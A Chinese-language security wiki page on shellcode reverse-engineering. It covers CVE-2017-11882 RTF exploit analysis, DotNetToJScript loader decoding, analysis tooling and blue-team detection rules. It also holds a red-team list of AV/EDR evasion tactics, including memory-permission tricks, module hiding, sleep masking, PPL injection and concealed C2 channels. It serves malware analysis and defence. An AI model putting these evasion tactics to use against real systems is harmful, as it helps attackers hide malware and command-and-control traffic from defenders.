##### CVE-2017-11882 漏洞触发与 Shellcode 定位
- **漏洞点**：`EQNEDT32.exe` (公式编辑器) 处理 `Equation Native` 对象时，`MTEF` 结构解析存在栈/堆缓冲区溢出。
- **动态调试回溯**：
    - 断点 `WinExec` -> 栈回溯定位关键函数 `0x4115A7`。
    - 单步跟踪至 `0x41160F` 处控制流劫持 (`JMP ESP` / `CALL ESP`)。
    - 栈上布局：`WinExec` 参数指针 -> `ExitProcess` 地址 -> Shellcode 起始地址。
- **静态提取 (核心补充)**：
    - 使用 `rtfobj.py malicious.rtf` 提取 `Object_0000.bin`。
    - 打开 Bin 文件，定位 `Equation Native` 数据流 (偏移 `0x...`)。
    - 直接提取 Shellcode 字节流 (以 `FC 48 83 E4 F0...` 或 `6A 30 68...` 等典型序言开头)，**无需动态调试即可获取完整 Shellcode**。

##### WHS 脚本分析与 DotNetToJScript 还原
- **脚本结构**：包含大量混淆变量名、字符串拼接、自定义 Base64 映射表。
- **解密还原流程**：
    1.  定义自定义 Base64 字母表映射表 (如 `./0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz`)。
    2.  编写 Python/JS 脚本实现逆向解码。
    3.  解码后获取标准 Base64 字符串 -> 再次 Base64 解码 -> 获取 `BinaryFormatter` 序列化二进制流。
    4.  搜索 `MZ` 头 -> 提取嵌入的 .NET Loader PE 文件。
- **Gadget 链识别**：反序列化对象图中包含 `System.Windows.Data.ObjectDataProvider` 或 `System.Activities.Presentation.WorkflowDesigner` 等高危 Gadget。
- **执行触发**：脚本调用 `DynamicInvoke` 或 `MethodInfo.Invoke` 触发 Gadget 链，最终执行 `Assembly.Load(rawBytes).EntryPoint.Invoke()`。

> **关联页面**：[[cve-2017-11882-rtf-exploitation-shellcode-extraction]] 完整复现此漏洞利用链；[[dotnettojscript-technique-loader-extraction]] 详细记录 DotNetToJScript 技术细节与 .NET Loader 提取方法。

---

## 分析工具链与自动化建议

| 场景 | 推荐工具/脚本 | 核心能力 |
|------|---------------|----------|
| 静态 Shellcode 提取 | `binwalk`、`pefile`、`resource_hacker`、`rtfobj` (oletools) | 从 PE 资源段/节区/Overlay/RTF 对象 提取原始 Shellcode |
| 静态 API 哈希还原 | `scdbg`、`speakeasy`、`ida_shellcode_hash_resolver.py` | 模拟执行/符号执行还原哈希对应 API |
| 动态调试自动化 | `x64dbg` + `Python脚本` / `WinDbg` + `JavaScript` | 断点命令记录参数、Trace Recording、内存断点 |
| 混淆去虚拟化 | `Binary Ninja` + `IL分析` / `Miasm` / `Triton` | 指令语义提取、控制流还原、符号执行 |
| CryptoAPI 解密拦截 | `API Monitor` / `Frida` / `自定义 Hook DLL` | 拦截 `CryptDeriveKey`/`CryptDecrypt` 捕获密钥明文 |
| Beacon 配置提取 | `grab_beacon_config`、`beacon_config_parser` | 从内存/磁盘 Beacon 镜像解析 C2、水印、管道名等 |
| EBP 链遍历分析 | `WinDbg` `!stack` / `x64dbg` Call Stack 窗口 | 可视化栈帧链，快速定位被劫持的返回地址 |
| WinINet 流量分析 | `Wireshark` / `Fiddler` / `API Monitor` | 还原 HTTP 请求/响应，提取下载载荷 |
| DotNetToJScript 还原 | `DotNetToJScript` (源码) / `ysoserial.net` / 自定义解码器 | 还原自定义 Base64、反序列化流、提取嵌入 PE |

> **关联页面**：[[cobalt-strike-powershell-stager-analysis]] 介绍 `grab_beacon_config` 实战用法；[[inceptor-av-edr-evasion-framework]] 展示 Shellcode 免杀框架对抗内存扫描的完整工作流。

---

## 检测与对抗视角

### 蓝队检测点

| 阶段 | 检测手段 | 典型规则/特征 |
|------|----------|--------------|
| DLL 劫持/白加黑 | Sysmon Event ID 7 (ImageLoad) | 合法进程加载非签名/非常驻目录/同名恶意 DLL |
| 资源段读取 | API 监控 `FindResource*`/`LoadResource`/`LockResource` | 短时间内连续调用 + 后续 `VirtualAlloc(RWX)` |
| RWX 内存分配 | Sysmon Event ID 8/10 / ETW `VirtualAlloc` | `PAGE_EXECUTE_READWRITE` + 非模块内存区 |
| 线程创建/劫持 | Sysmon Event ID 8 / EDR 回调 | **案例一/二**：`CreateThread` 入口指向 RWX 区；**案例三**：无新线程，但 `LoadLibrary` 返回后 EIP 异常跳转 |
| **EBP 链劫持** | **内存扫描/栈完整性校验** | **新增**：栈帧 `EBP` 链中返回地址指向非模块内存 (RWX/Heap/Stack) |
| RTF 漏洞利用 | 邮件网关/沙箱静态分析 | `rtfobj` 提取 Equation Native 对象、Shellcode 特征匹配、CVE-2017-11882 POC 特征 |
| WSH 脚本执行 | Sysmon Event ID 1 (Process Create) | `wscript.exe`/`cscript.exe` 启动、命令行含 Base64 长字符串、父进程为 `WINWORD.EXE`/`EQNEDT32.EXE` |
| DotNetToJScript | .NET 运行时 ETW / AMSI | `BinaryFormatter.Deserialize` 调用、 `DynamicInvoke`/`MethodInfo.Invoke` 反射调用、加载未签名程序集 (`Assembly.Load(byte[])`) |
| WinINet 网络连接 | Sysmon Event ID 3 (Network Connect) / EDR 网络监控 | 进程发起异常外连 (非浏览器、非系统进程)，目标为可疑 IP/域名 |
| CryptoAPI 异常调用 | ETW `Microsoft-Windows-CAPI2` / API Hooking | `CryptAcquireContext` (VERIFYCONTEXT) + `CryptDeriveKey` (AES) + 大量 `CryptDecrypt` 小块调用 |
| PE 手工映射 | 内存扫描 (pe-sieve, Moneta, MalMemDetect) | 节区权限异常、导入表未解析、模块未在 PEB 链表 |
| Beacon 行为 | 网络流量分析 / 管道监控 | 定时心跳、命名管道 `msagent_*`、`postex_*` |

### 红队对抗要点

- **内存权限最小化**：`VirtualAlloc` 先 `RW` 写入 → `VirtualProtect` 改 `RX` 执行（规避 RWX 扫描）
- **模块隐藏**：手工映射后**不插入 PEB 链表**、抹除 PE 头、伪造 `MEM_IMAGE` 属性（[[pe-manual-mapping-loader-implementation]] 详述 `MEM_IMAGE` 分配技巧）
- **API 哈希多样化**：每次编译生成唯一哈希算法/种子，对抗静态特征库
- **睡眠混淆**：Beacon `sleep_mask`/`userland_sleep` (FOLIAGE/Ekko/AceLdr) 隐藏线程上下文 ([[memory-scanning-tools-evasion-techniques]])
- **PPL 注入规避内存扫描**：注入 `WinTcb-Light` 级进程 (如 `wininit.exe`)，配合 BOF 修复 `CreateProcess` 句柄继承问题 ([[ppl-injection-createprocess-bof-fix]])
- **EBP 劫持隐蔽性**：选择调用链深处的返回地址、恢复现场后再跳转、或使用 `SetUnhandledExceptionFilter`/VEH 等异常劫持替代栈帧篡改。
- **C2 通道隐匿**：Malleable C2 Profile、域名前置、重定向器、SMB Beacon ([[c2-redirectors-malleable-c2-profiles]], [[cobalt-strike-external-c2-smb-beacon]])。
- **DotNetToJScript 免杀**：使用 `GadgetToJScript` 更新 Gadget、自定义序列化格式化器、混淆 Base64 字母表、利用 `System.Xml.XmlSerializer` 等替代 `BinaryFormatter`。

---

## 小结

Shellcode 逆向分析的本质是**「数据流追踪 + 控制流还原」**。掌握 **PEB 遍历 → 导出表哈希解析 → 关键 Call/Jmp 动态断点** 这套标准化方法论，配合 **RTF Equation Native 静态提取**、**DotNetToJScript 反序列化机制分析**、**自动化脚本处理混淆**，即可高效剥离外壳直击核心载荷。

实战中，四大典型变种并存：
1.  **标准派 (双层 Shellcode + WinINet 下载)**：`CreateThread` 显式执行，Stage 1 解密 Stage 2，Stage 2 联网下载 Beacon (案例一)，特征明显但通用性强。
2.  **本地解密派 (双层 Shellcode + CryptoAPI 本地配置)**：读取本地文件，CryptoAPI 解密嵌入 Beacon PE，手工映射执行 (案例二)，无网络下载特征，依赖文件落地。
3.  **隐蔽派 (单线程 + EBP 劫持 + CryptoAPI + 花指令)**：`DllEntryPoint` 早期执行、**EBP 链劫持返回地址** 无线程执行、**标准 CryptoAPI 解密**、大量花指令混淆 (案例三)，极大降低了 API 监控、线程创建、静态分析层面的检测面。
4.  **文档漏洞派 (CVE-2017-11882 + Equation Native + DotNetToJScript)**：利用 0day/1day 漏洞获得初始执行，投递 WSH 脚本，利用 .NET 反序列化/反射机制加载内存 Loader (案例四)，依赖漏洞利用与脚本引擎特性。

熟悉其各阶段关键 API 序列（`FindResource`→`VirtualAlloc`→`Crypt*`→`LoadLibrary` 返回劫持 / `InternetConnect`→`InternetReadFile` / `WinExec`→`wscript`→`Deserialize`→`DynamicInvoke`）、内存特征（RWX 分配、栈帧异常、堆内存下载、反序列化对象图）、执行流特征（无 `CreateThread`、EIP 从 `LoadLibrary` 返回处跳转 / `CALL` 下载缓冲区 / 反射调用入口），是蓝队溯源与红队免杀的共同必修课。

---

## 交叉引用索引

| 主题 | 页面 |
|------|------|
| PE 手工映射加载器完整实现 | [[pe-manual-mapping-loader-implementation]] |
| PE 导出表/导入表内部结构 | [[pe-export-table-internals]] / [[pe-import-table-internals]] |
| 进程注入与内存执行技术全景 | [[process-injection-tampering-techniques]] / [[aceldr-technical-analysis]] |
| Cobalt Strike Beacon 核心架构与 C2 | [[cobalt-strike-external-c2-smb-beacon]] / [[c2-redirectors-malleable-c2-profiles]] |
| Beacon Stager 载荷解密与配置提取 | [[cobalt-strike-powershell-stager-analysis]] |
| 内存扫描检测原理与 UDRL 规避 | [[memory-scanning-tools-evasion-techniques]] |
| EDR 进程创建监控绕过 | [[argument-spoofing-edr-evasion]] |
| PPL 进程注入与 BOF 修复 | [[ppl-injection-createprocess-bof-fix]] |
| Windows x86 Shellcode 编写教学 | [[windows-x86-stack-overflow-shellcode-execution]] |
| OLLVM 混淆去虚拟化自动化 | [[binary-ninja-ollvm-deobfuscation]] |
| 0x727 团队 Aggressor Script 工具包 | [[0x727-cobalt-strike-aggressor-script-toolkit]] |
| Inceptor 免杀框架完整工作流 | [[inceptor-av-edr-evasion-framework]] |
| Windows CryptoAPI 恶意样本解密实战 | [[windows-cryptapi-malware-shellcode-decryption]] |
| CVE-2017-11882 RTF 利用链复现 | [[cve-2017-11882-rtf-exploitation-shellcode-extraction]] |
| DotNetToJScript 技术与 Loader 提取 | [[dotnettojscript-technique-loader-extraction]] |
| ObjectDataProvider 反序列化 Gadget | [[dotnet-objectdataprovider-deserialization-gadget]] |
| XmlSerializer ExpandedWrapper Gadget | [[dotnet-xmlserializer-expandedwrapper-deserialization-gadget]] |

## 来源

- [3072-201906-202301_08](../sources/3072-201906-202301_08.md)
- [3072-201906-202301_14](../sources/3072-201906-202301_14.md)
- [3072-201906-202301_15](../sources/3072-201906-202301_15.md)
- [3072-201906-202301_18](../sources/3072-201906-202301_18.md)
